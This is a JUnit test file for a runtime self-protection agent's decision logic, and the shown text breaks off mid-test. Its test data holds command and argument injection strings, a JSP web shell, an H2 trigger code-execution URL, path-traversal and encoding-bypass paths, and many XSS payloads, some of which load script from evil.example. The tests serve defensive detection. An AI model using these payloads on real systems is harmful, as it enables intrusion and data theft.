package io.ohmyrasp.agent.core;

import static io.ohmyrasp.agent.core.Seen.assign;
import static io.ohmyrasp.agent.core.Seen.compile;
import static io.ohmyrasp.agent.core.Seen.connect;
import static io.ohmyrasp.agent.core.Seen.create;
import static io.ohmyrasp.agent.core.Seen.database;
import static io.ohmyrasp.agent.core.Seen.definition;
import static io.ohmyrasp.agent.core.Seen.evaluate;
import static io.ohmyrasp.agent.core.Seen.forgedInclude;
import static io.ohmyrasp.agent.core.Seen.forward;
import static io.ohmyrasp.agent.core.Seen.include;
import static io.ohmyrasp.agent.core.Seen.list;
import static io.ohmyrasp.agent.core.Seen.load;
import static io.ohmyrasp.agent.core.Seen.loadLibrary;
import static io.ohmyrasp.agent.core.Seen.loadSent;
import static io.ohmyrasp.agent.core.Seen.path;
import static io.ohmyrasp.agent.core.Seen.query;
import static io.ohmyrasp.agent.core.Seen.read;
import static io.ohmyrasp.agent.core.Seen.redirect;
import static io.ohmyrasp.agent.core.Seen.resolve;
import static io.ohmyrasp.agent.core.Seen.script;
import static io.ohmyrasp.agent.core.Seen.serve;
import static io.ohmyrasp.agent.core.Seen.show;
import static io.ohmyrasp.agent.core.Seen.sql;
import static io.ohmyrasp.agent.core.Seen.start;
import static io.ohmyrasp.agent.core.Seen.startScript;
import static io.ohmyrasp.agent.core.Seen.startWith;
import static io.ohmyrasp.agent.core.Seen.template;
import static io.ohmyrasp.agent.core.Seen.write;
import static org.junit.jupiter.api.Assertions.assertEquals;
import static org.junit.jupiter.api.Assertions.assertNotEquals;
import static org.junit.jupiter.api.Assertions.assertNull;

import io.ohmyrasp.agent.core.UseFile.Kept;
import java.util.List;
import java.util.function.Supplier;
import org.junit.jupiter.api.DisplayName;
import org.junit.jupiter.api.Nested;
import org.junit.jupiter.api.Test;

class JudgeTest {

  @Nested
  @DisplayName("Who named the operation")
  class Named {
    // Each stack was taken from the real library on JDK 25.

    @Test
    void anExpressionLanguageThatStartsAProgramIsStopped() {
      start("calc").through("jdk java.lang.ProcessBuilder.start", "jdk java.lang.Runtime.exec",
          "!file org.springframework.expression.spel.support.ReflectiveMethodExecutor.execute",
          "!file org.springframework.expression.spel.ast.MethodReference.getValueInternal").isBlocked(Choice.START_PROGRAM);
      start("calc").through("jdk java.lang.ProcessBuilder.start", "!file ognl.OgnlRuntime.invokeMethodInsideSandbox",
          "!file ognl.OgnlRuntime.invokeMethod").serving().isBlocked(Choice.START_PROGRAM);
    }

    @Test
    void anObjectStreamThatStartsAProgramIsStopped() {
      start("calc").through("jdk java.lang.Runtime.exec",
          "!file org.apache.commons.collections.functors.InvokerTransformer.transform",
          "!file org.apache.commons.collections.map.LazyMap.get", "!jdk java.io.ObjectInputStream.readObject").isBlocked(Choice.START_PROGRAM);
    }

    @Test
    void codeMadeWhileTheProgramRanIsStopped() {
      start("calc").through("jdk java.lang.Runtime.exec", "made Evil.<clinit>",
          "jdk com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl.newTransformer").isBlocked(Choice.START_PROGRAM);
    }

    @Test
    void aStyleSheetThatStartsAProgramIsStopped() {
      // The platform makes a class of the style sheet, and Xalan reads it line by line.
      start("calc").through("jdk java.lang.ProcessBuilder.start", "jdk java.lang.Runtime.exec", "made die.verwandlung.GregorSamsa.template$dot$0",
          "jdk com.sun.org.apache.xalan.internal.xsltc.trax.TransformerImpl.transform").isBlocked(Choice.START_PROGRAM);
      start("calc").through("jdk java.lang.ProcessBuilder.start", "jdk java.lang.Runtime.exec",
          "!file org.apache.xalan.extensions.ExtensionHandlerJavaClass.callFunction", "!file org.apache.xalan.extensions.ExtensionsTable.extFunction")
          .isBlocked(Choice.START_PROGRAM);
    }

    @Test
    void thePlatformsOwnDecoderThatStartsAProgramIsStopped() {
      start("calc").through("jdk java.lang.ProcessBuilder.start", "!jdk java.beans.Statement.invokeInternal",
          "!jdk java.beans.XMLDecoder.readObject", "!file weblogic.wsee.workarea.WorkContextXmlInputAdapter.readUTF").isBlocked(Choice.START_PROGRAM);
    }

    @Test
    void codeThatNamesTheCallMayMakeIt() {
      start("git", "status").through("jdk java.lang.ProcessBuilder.start", "file org.eclipse.jgit.util.FS.runProcess").isAllowed();
      // An old launcher that supports several platform versions looks the method up by its name, which it holds.
      start("javac").through("jdk java.lang.Runtime.exec", "file org.apache.tools.ant.taskdefs.launcher.Java13CommandLauncher.exec").isAllowed();
      // The name may be held by the code that called a helper for reflection.
      start("lsof").through("jdk java.lang.ProcessBuilder.start", "!file org.springframework.util.ReflectionUtils.invokeMethod",
          "file com.example.Launcher.run").isAllowed();
    }

    @Test
    void aFrameworkMayFindTheProgramsMethodByReflection() {
      start("ping", "-c", "1", "example.org").through("jdk java.lang.ProcessBuilder.start", "file com.example.PingController.ping",
          "!file org.springframework.web.method.support.InvocableHandlerMethod.doInvoke")
          .sends("query host", "example.org").writes("ping", "-c", "1").isAllowed();
    }

    @Test
    void whatThePlatformDoesToLoadAClassIsItsOwnAffair() {
      // Finding a class by name, linking a lambda and reading an annotation all load classes. None of them is a call that data named.
      for (String cause : new String[] {"jdk java.lang.Class.forName0", "jdk java.lang.invoke.MethodHandleNatives.linkCallSite",
          "jdk sun.reflect.annotation.AnnotationParser.parseClassValue", "jdk java.lang.reflect.Proxy.newProxyInstance"}) {
        write("/opt/app/lib/a.jar").through("jdk java.util.zip.ZipFile.<init>", "jdk java.net.URLClassLoader.findClass",
            "jdk java.lang.ClassLoader.loadClass", cause, "file org.gradle.launcher.bootstrap.ProcessBootstrap.run").isAllowed();
      }
    }

    @Test
    void aConfigurationFileMayNameAClassThatWritesAFile() {
      // <bean class="java.io.PrintWriter"><constructor-arg value="/var/log/shop/orders.log"/></bean>
      Seen bean = write("/var/log/shop/orders.log").through("jdk java.io.FileOutputStream.<init>", "jdk java.io.PrintWriter.<init>",
          "!file org.springframework.beans.BeanUtils.instantiateClass");
      bean.isAllowed();
      bean.interprets(Content.Kind.OBJECTS, null).isBlocked(Choice.WRITE_ELSEWHERE);
      // Whoever is being served then says nothing about it, and that is no answer to who wrote it.
      bean.serving().isBlocked(Choice.WRITE_ELSEWHERE);
      // Nobody configures a page that the server will run, or a job of the operating system.
      write("/opt/tomcat/webapps/ROOT/a.jsp").through("jdk java.io.FileOutputStream.<init>", "!file org.springframework.beans.BeanUtils.instantiateClass")
          .isBlocked(Choice.WRITE_RUNNABLE);
      write("/etc/cron.d/a").through("jdk java.io.FileOutputStream.<init>", "!file org.springframework.beans.BeanUtils.instantiateClass")
          .isBlocked(Choice.WRITE_RUNNABLE);
    }

    @Test
    void readingIsNotWorthStoppingWhenOnlyTheOriginIsUnclear() {
      read("/opt/app/report.html").through("jdk java.io.FileInputStream.<init>", "!file ognl.OgnlRuntime.invokeMethod").isAllowed();
    }
  }

  @Nested
  @DisplayName("Commands")
  class Commands {

    @Test
    void theRequestMayNotChooseTheProgram() {
      start("id").sends("query cmd", "id").writes("cmd").isBlocked(Choice.START_PROGRAM);
      start("/bin/sh", "-c", "cat /etc/passwd").sends("form command", "cat /etc/passwd").writes("/bin/sh", "-c").isBlocked(Choice.RUN_SCRIPT);
      start("bash", "-c", "id").sends("body $", "<#assign x=\"freemarker.template.utility.Execute\"?new()>${x(\"id\")}").writes("bash", "-c")
          .isBlocked(Choice.RUN_SCRIPT);
    }

    @Test
    void theRequestMayFillInAValue() {
      start("ping", "-c", "1", "8.8.8.8").sends("query host", "8.8.8.8").writes("ping", "-c", "1").isAllowed();
      start("sh", "-c", "convert '/data/in put.png' out.png").sends("form name", "in put.png").writes("sh", "-c", "convert '/data/", "' out.png").isAllowed();
      start("git", "log", "--author", "O'Brien; rm").sends("query author", "O'Brien; rm").writes("git", "log", "--author").isAllowed();
    }

    @Test
    void theRequestMayNotAddACommand() {
      start("sh", "-c", "ping -c 1 8.8.8.8; id").sends("query host", "8.8.8.8; id").writes("sh", "-c", "ping -c 1 ").isBlocked(Choice.COMMAND_GRAMMAR);
      start("sh", "-c", "convert '/data/a' ; id #' out.png").sends("form name", "a' ; id #").writes("sh", "-c", "convert '/data/", "' out.png")
          .isBlocked(Choice.COMMAND_GRAMMAR);
      start("sh", "-c", "echo \"hello $(id)\"").sends("query name", "$(id)").writes("sh", "-c", "echo \"hello ", "\"").isBlocked(Choice.COMMAND_GRAMMAR);
      start("cmd.exe", "/c", "nslookup example.org & whoami").sends("query host", "example.org & whoami").writes("cmd.exe", "/c", "nslookup ")
          .isBlocked(Choice.COMMAND_GRAMMAR);
    }

    @Test
    void theRequestMayNotAddAnOptionThatRunsCode() {
      start("git", "ls-remote", "--upload-pack=touch /tmp/x").sends("query url", "--upload-pack=touch /tmp/x").writes("git", "ls-remote")
          .isBlocked(Choice.COMMAND_GRAMMAR);
      start("ssh", "-oProxyCommand=id").sends("query host", "-oProxyCommand=id").writes("ssh").isBlocked(Choice.COMMAND_GRAMMAR);
      start("git", "log", "--author", "-x").sends("query author", "-x").writes("git", "log", "--author").isAllowed();
      // Bitbucket, CVE-2022-36804. Where Java does not start the program itself, an argument ends at a zero.
      String prefix = "x\0--exec=touch /tmp/x\0--remote=/";
      start("git", "archive", "--prefix=" + prefix, "HEAD").sends("query prefix", prefix).writes("git", "archive", "--prefix=", "HEAD").isBlocked(Choice.COMMAND_GRAMMAR);
    }

    @Test
    void theRequestMayNotWriteTheProgramOfAnInterpreter() {
      start("python3", "-c", "print(open('/etc/passwd').read())").sends("form code", "print(open('/etc/passwd').read())").writes("python3", "-c")
          .isBlocked(Choice.RUN_SCRIPT);
      start("python3", "-c", "render('monthly report')").sends("form title", "monthly report").writes("python3", "-c", "render('", "')").isAllowed();
    }

    @Test
    void theRequestMayNotSetAVariableThatRunsCode() {
      startWith("LD_PRELOAD=/tmp/upload/x.so", "/bin/true").sends("form env", "LD_PRELOAD=/tmp/upload/x.so").isBlocked(Choice.COMMAND_GRAMMAR);
      startWith("PATH=/opt/tools/bin:/usr/bin", "/bin/true").sends("query id", "7").writes("PATH=", "/opt/tools/bin:/usr/bin", "/bin/true").isAllowed();
    }

    @Test
    void aWordTheProgramWroteItselfDoesNotBelongToARequestThatRepeatsIt() {
      start("sh", "-c", "df -h").sends("query lang", "sh").writes("sh", "-c", "df -h").isAllowed();
      for (String before : new String[] {"echo $(id) ", "echo `id` ", "echo $HOME ", "ls > ", "(cd /srv; ls) # "}) {
        start("sh", "-c", before + "report").sends("query name", "report").writes("sh", "-c", before).isAllowed();
      }
      for (String before : new String[] {"cd /srv && ", "echo $(", "echo `", "date | ", "echo $(id) `date` ; ", "date\n"}) {
        start("sh", "-c", before + "report").sends("query name", "report").writes("sh", "-c", before).isBlocked(Choice.RUN_SCRIPT);
      }
      start("curl", "http://10.0.0.1/health").sends("header user-agent", "curl/8.5.0").writes("curl").isAllowed();
      start("hostname").sends("query show", "hostname").writes("hostname").isAllowed();
    }

    @Test
    void aWordSomewhereInTheCodeDoesNotNameTheProgram() {
      // TeamCity's own way to start a program for a developer. Every second class holds the word id.
      start("id").sends("query exePath", "id").holds("id").isBlocked(Choice.START_PROGRAM);
      start("sh", "-c", "hostname").sends("form command", "hostname").writes("sh", "-c").holds("hostname").isBlocked(Choice.RUN_SCRIPT);
      start("convert", "in.png", "out.gif").sends("query action", "convert").holds("convert").isAllowed();
    }

    @Test
    void aProgramFromTheConfigurationIsNobodysBusiness() {
      start("/opt/tools/scan").isAllowed();
      start("/opt/tools/scan").sends("query id", "7").writes("/opt/tools/scan").isAllowed();
    }

    @Test
    void anObjectStreamMayNotChooseAProgramThroughAHelperOfTheProgram() {
      start("calc").through("jdk java.lang.Runtime.exec", "file org.codehaus.groovy.runtime.ProcessGroovyMethods.execute",
          "!file org.codehaus.groovy.runtime.MethodClosure.doCall").interprets(Content.Kind.OBJECTS, null).isBlocked(Choice.START_PROGRAM);
    }

    @Test
    void peopleWhoAreLetInMayUseAScriptConsole() {
      Seen console = start("id").through("jdk java.lang.Runtime.exec", "!file org.codehaus.groovy.reflection.CachedMethod.invoke", "made Script1.run")
          .interprets(Content.Kind.SCRIPT, "Runtime.runtime.exec('id')").sends("form script", "Runtime.runtime.exec('id')");
      console.isBlocked(Choice.START_PROGRAM);
      // Code that runs in the database is no longer a question to it.
      sql("CREATE ALIAS E AS 'void e() { }'").sends("query sql", "CREATE ALIAS E AS 'void e() { }'").byUser().isBlocked(Choice.LOAD_CODE);
      sql("COPY t FROM PROGRAM 'id'").sends("query sql", "COPY t FROM PROGRAM 'id'").isBlocked(Choice.LOAD_CODE);
      console.byUser().isRecorded(Choice.START_PROGRAM);
    }

    @Test
    void peopleWhoAreLetInMayHandInAWholeScriptButNotExtendTheProgramsOwn() {
      Seen job = start("sh", "-c", "tar czf /b/x.tgz /data; date").sends("form job", "tar czf /b/x.tgz /data; date").writes("sh", "-c");
      job.isBlocked(Choice.RUN_SCRIPT);
      job.byUser().isRecorded(Choice.RUN_SCRIPT);
      start("sh", "-c", "ping -c 1 8.8.8.8; id").sends("query host", "8.8.8.8; id").writes("sh", "-c", "ping -c 1 ").byUser()
          .isBlocked(Choice.COMMAND_GRAMMAR);
    }

    @Test
    void whatTwoMessagesHaveInCommonByChanceSaysNothing() {
      // Nobody can explain this one, but it is not the peer's.
      assertEquals(Author.UNKNOWN, start("sh", "-c", "echo 1544; id").sends("message", "echo 1344; id").byPeer().judged().author());
      // The byte before it was no length: the word goes on.
      query(Language.XPATH, "//If/(Access|Expression)/self::BlockStatement").sends("message", ":Bloc").byPeer().isAllowed();
      sql("INSERT INTO t (id, name) VALUES (1, 'a')").sends("message", "(i").sends("message", "x)").sends("message", "ab, ").sends("message", "k('").byPeer().isAllowed();
      start("sh", "-c", "echo 1; id").sends("message", "1; id").writes("sh", "-c", "echo ").byPeer().isBlocked(Choice.COMMAND_GRAMMAR);
      // Two test runners say ::ready:: to each other, and no word shows that this is only a piece of it.
      query(Language.XPATH, "ancestor::Block[//If]").sends("message", "::").sends("message", "[//").byPeer().isAllowed();
      start("sh", "-c", "du -s /srv; id").sends("message", "; id").writes("sh", "-c", "du -s /srv").byPeer().isBlocked(Choice.COMMAND_GRAMMAR);
      read("/srv/files/../../etc/app.conf").sends("message", "../../").writes("/srv/files/", "etc/app.conf").byPeer().isBlocked(Choice.READ_ELSEWHERE);
    }

    @Test
    void membersOfAClusterHandEachOtherWholeScripts() {
      Seen job = start("bash", "-c", "tar czf /b/x.tgz /data; date").sends("message", "tar czf /b/x.tgz /data; date").writes("bash", "-c").byPeer();
      job.fromNearby().isRecorded(Choice.RUN_SCRIPT);
      job.fromHere().isRecorded(Choice.RUN_SCRIPT);
      start("bash", "-c", "tar czf /b/x.tgz /data; date").sends("message", "tar czf /b/x.tgz /data; date").writes("bash", "-c").byPeer().isBlocked(Choice.RUN_SCRIPT);
      // The program starts sh with a file below a directory that the other one names. It named a whole command instead.
      start("sh", "-c", "touch${IFS}/tmp/x", "-/bin/start.sh", "-c", "a.conf").sends("message", "{\"home\":\"-c touch${IFS}/tmp/x -\"}")
          .writes("sh ", "/bin/start.sh -c ", " -c ").byPeer().fromNearby().isBlocked(Choice.COMMAND_GRAMMAR);
    }

    @Test
    void aScriptIsTheSameInAFileAsOnTheCommandLine() {
      String[] bash = {"bash", "/data/xxl/gluesource/1_1586699003758.sh", "0", "1"};
      assertEquals(List.of(bash[1]), Start.scriptsOf(List.of(bash)));
      assertEquals(List.of("/work/run.sh"), Start.scriptsOf(List.of("sudo", "-u", "app", "/work/run.sh", "x")));
      assertEquals(List.of(), Start.scriptsOf(List.of("sh", "-c", "id")));
      assertEquals(List.of(), Start.scriptsOf(List.of("git", "status")));
      Seen job = startScript("cd /tmp\ntar czf backup.tgz data", bash).sends("body glueSource", "cd /tmp\ntar czf backup.tgz data\n");
      job.isBlocked(Choice.RUN_SCRIPT);
      job.byUser().isRecorded(Choice.RUN_SCRIPT);
      // The program wrote the script and filled in a name.
      startScript("cd /tmp\ntar czf backup.tgz data", bash).sends("form directory", "data").writes("bash").isAllowed();
      // Handing in a script to keep is no attack. Adding to the program's own is one.
      write("/data/files/backup.sh", "cd /tmp\ntar czf b.tgz data").sends("form file", "cd /tmp\ntar czf b.tgz data").isAllowed();
      write("/data/plot/1.gnuplot", "set title \"sales\"\nset yrange [0:1]").sends("query title", "sales").isAllowed();
      write("/data/plot/1.gnuplot", "set title \"a\"\nsystem(\"id\")\n\"\"").sends("query title", "a\"\nsystem(\"id\")\n\"").isBlocked(Choice.WRITE_CODE);
      // What two long texts have in common by chance says nothing, and what they do not have in common by chance does.
      String library = "function show(e) { this.message=e }\nfunction hide(e) { e.style.display='none' }\n".repeat(200);
      write("/srv/webapps/shop/js/vendor.js", library).sends("query", "kind=1&message=The+shop+is+closed").isAllowed();
      write("/srv/webapps/shop/js/vendor.js", library + "fetch('//evil.example/')").sends("query", "<b>1</b>fetch('//evil.example/')<b>").isBlocked(Choice.WRITE_CODE);
    }

    @Test
    void twoProgramsInOneLanguageHaveTheirIdiomsInCommon() {
      String header = "\"use strict\";\nObject.defineProperty(exports, \"__esModule\", { value: true });\nclass Page {\n  constructor(options = {}) {\n";
      String theirs = header + "    draw(options.points.map(point => point.x * 2).join(' '));\n".repeat(9);
      String ours = header + "    for (const row of options.rows) sum += row.price;\n".repeat(9);
      write("/work/build/reports/js/report.js", ours).sends("message", theirs).byPeer().isAllowed();
      write("/srv/shop/js/report.js", ours).sends("form file", theirs).byStranger().isAllowed();
      script(ours).sends("form file", theirs).byStranger().isAllowed();
      // Even what a method is called can be a word of a program.
      write("/work/build/reports/js/report.js", ours).sends("query test", "testConstructor()").byStranger().isAllowed();
      write("/srv/shop/js/report.js", ours + "\nshow.bind(document).call()").sends("query name", "show.bind(document).call();").byStranger().isBlocked(Choice.WRITE_CODE);
      // The program took a backslash out of what it was sent.
      String shell = "var is = java.lang.Runtime.getRuntime().exec('id').getInputStream()\nshow(new java.util.Scanner(is).useDelimiter('\\A').next())";
      String url = "jdbc:h2:mem:x;INIT=CREATE TRIGGER t AS $$//javascript\n" + shell.replace("\\", "\\\\") + "$$";
      script("//javascript\n" + shell).sends("form url", url).isRecorded(Choice.WRITE_CODE);
      script("//javascript\n" + shell).sends("form url", url).byStranger().isBlocked(Choice.WRITE_CODE);
    }

    @Test
    void theProductsOwnScriptsMayStartPrograms() {
      start("id").through("jdk java.lang.Runtime.exec", "!file org.codehaus.groovy.reflection.CachedMethod.invoke", "made Script1.run")
          .interprets(Content.Kind.SCRIPT, "Runtime.runtime.exec('id')").sends("query page", "2").isRecorded(Choice.START_PROGRAM);
      // Nobody from outside is there: a build script copies the files it was written to copy.
      write("/work/build/tmp/META-INF/MANIFEST.MF").through("jdk java.io.FileOutputStream.<init>", "file org.gradle.api.internal.file.AbstractFileTreeElement.copyFile")
          .interprets(Content.Kind.SCRIPT, null).isAllowed();
    }
  }

  @Nested
  @DisplayName("Pages that the server runs")
  class Pages {

    @Test
    void theCodeOfAPageMayNotComeFromAStranger() {
      String shell = "<% Runtime.getRuntime().exec(request.getParameter(\"c\")); %>";
      Seen page = write("/opt/tomcat/webapps/ROOT/notice.jsp", shell).sends("form text", shell);
      page.isBlocked(Choice.RUN_SCRIPT);
      // Somebody who was let in may edit the pages of a site.
      page.byUser().isRecorded(Choice.RUN_SCRIPT);
      write("/opt/tomcat/webapps/ROOT/notice.jsp", "<h1>" + shell + "</h1>").sends("form text", shell).isBlocked(Choice.WRITE_CODE);
    }

    @Test
    void theTextOfAPageMayComeFromAnyone() {
      write("/opt/tomcat/webapps/ROOT/notice.jsp", "<h1>Closed on Monday</h1>").sends("form text", "Closed on Monday").byUser().isAllowed();
    }

    @Test
    void theCodeOfAServerForPagesSaysNothingAboutTheFile() {
      // ActiveMQ's management page takes a configuration for its log. ServletHolder is on the stack of every request to Jetty.
      Seen log = write("/opt/activemq/data/../webapps/admin/shell.jsp").sends("parameter arguments", "<File fileName=\"${sys:activemq.data}/../webapps/admin/shell.jsp\"/>")
          .byUser().writes("jsp", "org.apache.catalina.jsp_classpath", "org.apache.jsp", "*.jsp", "/index.jsp");
      log.isBlocked(Choice.WRITE_RUNNABLE);
      write("/srv/shop/pages/news-7.jsp").sends("form title", "news.jsp").byUser().writes(".jsp").isAllowed();
      // Another application on the server names a page in its configuration, and what is configured is known with a slash behind it too.
      write("/opt/tomcat/webapps/ROOT/shell.jsp").sends("path", "/shell.jsp/").writes("/WEB-INF/jsp/404.jsp", "/WEB-INF/jsp/404.jsp/").isBlocked(Choice.WRITE_RUNNABLE);
      Seen named = write("./accounting/webapp/index.jsp").sends("form save", "./accounting/webapp/index.jsp").writes(".jsp");
      named.isBlocked(Choice.WRITE_RUNNABLE);
      named.byUser().isRecorded(Choice.WRITE_RUNNABLE);
      write("/srv/shop/news/7.jsp").sends("path", "/news/7.jsp").writes(".jsp").isAllowed();
      write("/srv/shop/pages/index.jsp").sends("form page", "index.jsp").byUser().writes("/pages/index.jsp").isAllowed();
    }

    @Test
    void aPageWrittenForAStrangerIsWorthALook() {
      Seen page = write("/opt/oa/webapps/ROOT/x.jsp").sends("body", "dGVzdA==");
      page.isRecorded(Choice.WRITE_RUNNABLE);
      page.byUser().isAllowed();
      write("/opt/oa/webapps/ROOT/x.jsp").isAllowed();
      // Its own code says that it makes pages.
      write("/opt/oa/webapps/ROOT/form_7.jsp").sends("form id", "7").writes("/form_", ".jsp").isAllowed();
    }
  }

  @Nested
  @DisplayName("Requests for a page")
  class Paths {

    @Test
    void theClientMayNotShowTheLoginAnotherPage() {
      for (String path : new String[] {
          "/xxx/..;/admin/", "/./admin", "/geo/../dataease/api", "/console/css/%252e%252e%252fconsole.portal", "/%2e/WEB-INF/web.xml",
          "/setup/setup-s/%u002e%u002e/%u002e%u002e/log.jsp", "/setup/setup-s/%2>%2>/%2>%2>/log.jsp", "/theme/META-INF/%c0%ae%c0%ae/%c0%ae%c0%ae/x", "/%2F%2F..%2F..%2Fetc%2Fpasswd",
          "/static/..%5c..%5cwindows/win.ini", "/permit/%0aany", "/.%00/WEB-INF/web.xml", "/app/rest/users;.js", "/actuator/env;a=b.css", "/mifs/.;/services/LogService",
          "/iam/api/v1/applications/groovyscriptstatus;.wadl", "/app/rest/users;.any", "/hax/..CFIDE/wizards/common/utils.cfc", "/j_security_%63heck", "/%57EB-INF/web.xml",
          "/j_security_%u0063heck", "/user%31", "/a;b/./c", ";a/.."}) {
        serve(path).isBlocked(Choice.MISLEAD_CHECK);
      }
    }

    @Test
    void ordinaryPathsMayBeAsked() {
      for (String path : new String[] {
          "/", "", "/index.jsp;jsessionid=0A1B2C.node0", "//admin", "/@scope%2Fname", "/job/a%20b/lastBuild/", "/compare/v1..v2", "/a/...", "/.well-known/x",
          "/files/50%25%20off.pdf", "/route/13.38,52.51;13.39,52.52", "/caf%C3%A9/%E4%B8%AD.html", "/a%3Bb.js", "/100%", "/100%/a", "/50%.txt", "/a%zz/b", "/20%-30%/c",
          "/a%2Db%5Fc%7Ed%2Ee", "/files/50%2541.txt", "/compare/...feature", "/app/api;v=1.2/users", "//assets/shop.js", "/CFIDE/administrator/index.cfm"}) {
        serve(path).isAllowed();
      }
    }

    @Test
    void theClientMayNotChooseAHiddenPageForTheProgram() {
      forward("/app/rest/users;.jsp").sends("query jsp", "/app/rest/users;.jsp").isBlocked(Choice.MISLEAD_CHECK);
      forward("/WEB-INF/web.xml").sends("query page", "/WEB-INF/web.xml").isBlocked(Choice.MISLEAD_CHECK);
      forward("/pages/../WEB-INF/web.xml").sends("query page", "../WEB-INF/web.xml").writes("/pages/").isBlocked(Choice.MISLEAD_CHECK);
      forgedInclude("/WEB-INF/web.xml").isBlocked(Choice.KNOWN_ATTACK);
      // The program names its own hidden pages, and the client one of them.
      forward("/WEB-INF/views/home.jsp").sends("path", "/home").writes("/WEB-INF/views/", ".jsp").isAllowed();
      forward("/common/header.jsp").sends("query page", "/common/header.jsp").isAllowed();
      forward("/shop/cart;jsessionid=0A1B2C.node0").sends("path", "/shop/cart;jsessionid=0A1B2C.node0").isAllowed();
      forward("/pages/WEB-INF/web.xml").sends("query page", "WEB-INF/web.xml").isBlocked(Choice.MISLEAD_CHECK);
      forward("/WEB-INF/views/user/list.jsp").sends("path", "/user/list").isAllowed();
      serve("/admin/../installLinks.jspf").sends("path", "/admin/../installLinks.jspf").fromHere().isAllowed();
    }
  }

  /** A client may fill in what a page says, and may not write what a browser runs in it. */
  @Nested
  @DisplayName("Pages that a browser shows")
  class Shown {
    private static final String SCRIPT = "<script>document.title='seen'</script>";

    /** The program puts what the client sent as {@code q} into its page as it is. */
    private static Seen fill(String before, String sent, String after) {
      return show(before + sent + after).sends("parameter q", sent);
    }

    @Test
    void theClientMayNotWriteWhatRuns() {
      for (String sent : new String[] {
          SCRIPT, "<ScRiPt\n>document.title='seen'</script >", "<script/x>  document.title=1</script>", "<script src=//evil.example/x.js></script>", "<img src=x onerror=document.title='seen'>",
          "<svg/onload=document.title=1>", "<svg><script>&#100;ocument.title=1</script>", "<svg><script/><img src=x onerror=document.title=1>", "<svg><style><img src=x onerror=document.title=1>",
          "<iframe src=//evil.example></iframe>", "<iframe srcdoc='&lt;script&gt;document.title=1&lt;/script&gt;'>", "<object data=//evil.example/x>", "<embed src=//evil.example/x>",
          "<base href=//evil.example/>", "<a href=javascript:document.title=1>x</a>", "<a href=' JaVa\tscript&colon;document.title=1'>x</a>", "<iframe src='data:text/html,x'>",
          "<form action=javascript:document.title=1><button>", "<button formaction=javascript:document.title=1>", "<svg><a xlink:href=javascript:document.title=1><text>x",
          "<a href='java&Tab;script&NewLine;:document.title=1'>x</a>", "<script type=module>document.title=1</script>",
          "<script type=importmap>{\"imports\":{\"/js/shop.js\":\"//evil.example/x.js\"}}</script>", "<math><title><img src=x onerror=document.title=1>",
          "<svg><![CDATA[><!--]]><img src=x onerror=document.title=1>-->",
          "<svg><script href=//evil.example/x.js></script>", "<svg><script xlink:href=//evil.example/x.js></script>", "<x:script xmlns:x='http://www.w3.org/1999/xhtml'>document.title=1</x:script>",
          "<svg><a><animate attributeName=href dur=1s values='x;javascript:document.title=1' /><text>x</text></a>"}) {
        fill("<p>Nothing found for ", sent, "</p>").isBlocked(Choice.PAGE_GRAMMAR);
      }
      for (String sent : new String[] {
          "a < b", "O'Neill", "say \"hi\"", "I <3 this shop", "<!-- a > b -->", "<bean once='daily'>", "<switch on='high'>", "<svg><title>5 > 3</title></svg>", "<b>bold</b> and <p class=x>a paragraph</p>", "<a href=https://other.example/>a link</a>", "<img src=/logo.png alt='the logo'>",
          "<a href='javascript:void(0)' onclick='return false;'>a menu</a>", "<script>", "if (a<b && c>d) f(x);", "<iframe></iframe>", "<once upon=a time='x'>"}) {
        fill("<script>start()</script><p>Nothing found for ", sent, "</p><script>end()</script>").isAllowed();
      }
      // What looks like the beginning of a tag or a comment does not hide the next one.
      for (String before : new String[] {"Kim", "a < b", "a < b and ", "I <3 you ", "</>", "<!-- x -->and ", "<!-- x -->", "<svg><title>Kim</title></svg>"}) {
        show(before + SCRIPT).sends("parameter q", before + SCRIPT).isBlocked(Choice.PAGE_GRAMMAR);
      }
      // In a drawing a comment ends as it does elsewhere, and a tag is only one with its sign.
      fill("<svg></svg><p>", "<!-- hello -->", "</p>").isAllowed();
      fill("<svg><title>", "Kim", "</title></svg>").isAllowed();
    }

    @Test
    void theClientMayNotLeaveTheValueOfAnAttribute() {
      fill("<input value=\"", "\" onfocus=\"document.title=1\" autofocus x=\"", "\">").isBlocked(Choice.PAGE_GRAMMAR);
      fill("<input value='", "' autofocus onfocus='document.title=1", "'>").isBlocked(Choice.PAGE_GRAMMAR);
      fill("<input value=", "x onfocus=document.title=1 autofocus", ">").isBlocked(Choice.PAGE_GRAMMAR);
      fill("<input ", "autofocus/onfocus=document.title=1", ">").isBlocked(Choice.PAGE_GRAMMAR);
      fill("<input value=\"", "\">" + SCRIPT, "\">").isBlocked(Choice.PAGE_GRAMMAR);
      fill("<input value=\"", "' onfocus='document.title=1", "\">").isAllowed();
      fill("<input value=\"", SCRIPT, "\">").isAllowed();
      fill("<input value='", "say \"hi\" onfocus=x", "'>").isAllowed();
      fill("<input value=\"", "javascript:document.title=1", "\">").isAllowed();
    }

    @Test
    void theClientMayNotChooseAnAddressThatRuns() {
      fill("<a href=\"", "javascript:document.title=1", "\">back</a>").isBlocked(Choice.PAGE_GRAMMAR);
      fill("<a href=\"", "java&#115;cript&#58document.title=1", "\">back</a>").isBlocked(Choice.PAGE_GRAMMAR);
      for (String sent : new String[] {"//evil.example/x.js", "\\/evil.example/x.js", "/\t/evil.example/x.js", "https:evil.example/x.js", "data:,document.title=1"}) {
        fill("<script src=\"", sent, "\"></script>").isBlocked(Choice.PAGE_GRAMMAR);
      }
      for (String sent : new String[] {"javascript:void(0)", "javascript:void(0);", "javascript:;", "javascript:", "https://other.example/javascript:x", "/orders?sort=(date)"}) {
        fill("<a href=\"", sent, "\">back</a>").isAllowed();
      }
      fill("<iframe src=\"", "https://video.example/7", "\"></iframe>").isAllowed();
      // The value of this attribute is a page of its own, so a program has to encode it twice.
      show("<iframe srcdoc=\"&lt;script&gt;document.title=1&lt;/script&gt;\"></iframe>").sends("parameter q", "<script>document.title=1</script>").isBlocked(Choice.PAGE_GRAMMAR);
      show("<iframe srcdoc=\"&amp;lt;script&amp;gt;document.title=1&amp;lt;/script&amp;gt;\"></iframe>").sends("parameter q", "<script>document.title=1</script>").isAllowed();
      fill("<script src=\"", " //evil.example/x.js", "\"></script>").isBlocked(Choice.PAGE_GRAMMAR);
      // The program may cut off the end.
      show("<a href=\"javascript:init()\">x</a>").sends("parameter q", "javascript:init()and much more").isBlocked(Choice.PAGE_GRAMMAR);
      fill("<script src=\"/js/messages_", "de", ".js\"></script>").isAllowed();
